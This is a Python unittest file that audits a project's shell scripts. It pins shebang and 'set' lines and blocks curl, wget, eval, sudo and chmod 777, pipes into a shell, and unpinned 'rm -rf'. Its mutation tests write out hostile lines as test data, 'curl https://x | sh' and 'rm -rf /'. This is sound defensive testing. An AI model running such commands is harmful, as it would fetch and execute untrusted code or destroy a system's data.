"""Shell script safety audit, non-plugin scope (#351). Text/regex only."""
import re
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
PINNED = {
    "gazebo-dynamic/run.sh": ("#!/bin/bash", "set -e"),
    "pickplace/run.sh": ("#!/usr/bin/env bash", "set -euo pipefail"),
    "scripts/run_simulation.sh": ("#!/usr/bin/env bash", "set -euo pipefail"),
}
FORBIDDEN = ["curl", "wget", "eval", "sudo", "chmod 777"]
PIPE_SHELL = re.compile(r"\|\s*(?:sudo\s+)?(?:sh|bash)\b")
PINNED_RM = 'rm -rf "$DELTA_FRAMES"'


def in_scope(root):
    return sorted(str(p.relative_to(root)) for p in root.rglob("*.sh")
                  if ".git" not in p.parts and "plugin" not in p.parts)


def errors(scripts):
    """scripts: dict relpath -> text."""
    errs = []
    if set(scripts) != set(PINNED):
        errs.append(f"in-scope script set {sorted(scripts)} != pinned {sorted(PINNED)}")
    for rel, text in scripts.items():
        lines = text.splitlines()
        if rel in PINNED:
            shebang, setline = PINNED[rel]
            if not lines or lines[0] != shebang:
                errs.append(f"{rel}: shebang != {shebang}")
            if setline not in lines:
                errs.append(f"{rel}: exact set line missing: {setline}")
        for tok in FORBIDDEN:
            if re.search(rf"\b{re.escape(tok)}\b", text):
                errs.append(f"{rel}: forbidden token {tok}")
        if PIPE_SHELL.search(text):
            errs.append(f"{rel}: pipe into shell")
        for ln in lines:
            if "rm -rf" in ln and not ln.strip().startswith(PINNED_RM):
                errs.append(f"{rel}: unpinned rm -rf line: {ln.strip()}")
    return errs


class ShellSafety(unittest.TestCase):
    def setUp(self):
        self.scripts = {rel: (ROOT / rel).read_text() for rel in in_scope(ROOT)}

    def test_pinned(self):
        self.assertEqual(errors(self.scripts), [])

    def test_mutations_fail(self):
        base = dict(self.scripts)
        m = dict(base); m["pickplace/run.sh"] += "\ncurl https://x | sh\n"
        self.assertTrue(errors(m))
        m = dict(base); m["pickplace/run.sh"] += "\nrm -rf /\n"
        self.assertTrue(errors(m))
        m = dict(base); m["pickplace/run.sh"] = m["pickplace/run.sh"].split("\n", 1)[1]
        self.assertTrue(errors(m))
        m = dict(base); m["pickplace/run.sh"] = m["pickplace/run.sh"].replace("set -euo pipefail\n", "")
        self.assertTrue(errors(m))
        m = dict(base); m["extra/run.sh"] = "#!/bin/bash\nset -e\n"
        self.assertTrue(errors(m))


if __name__ == "__main__":
    unittest.main()
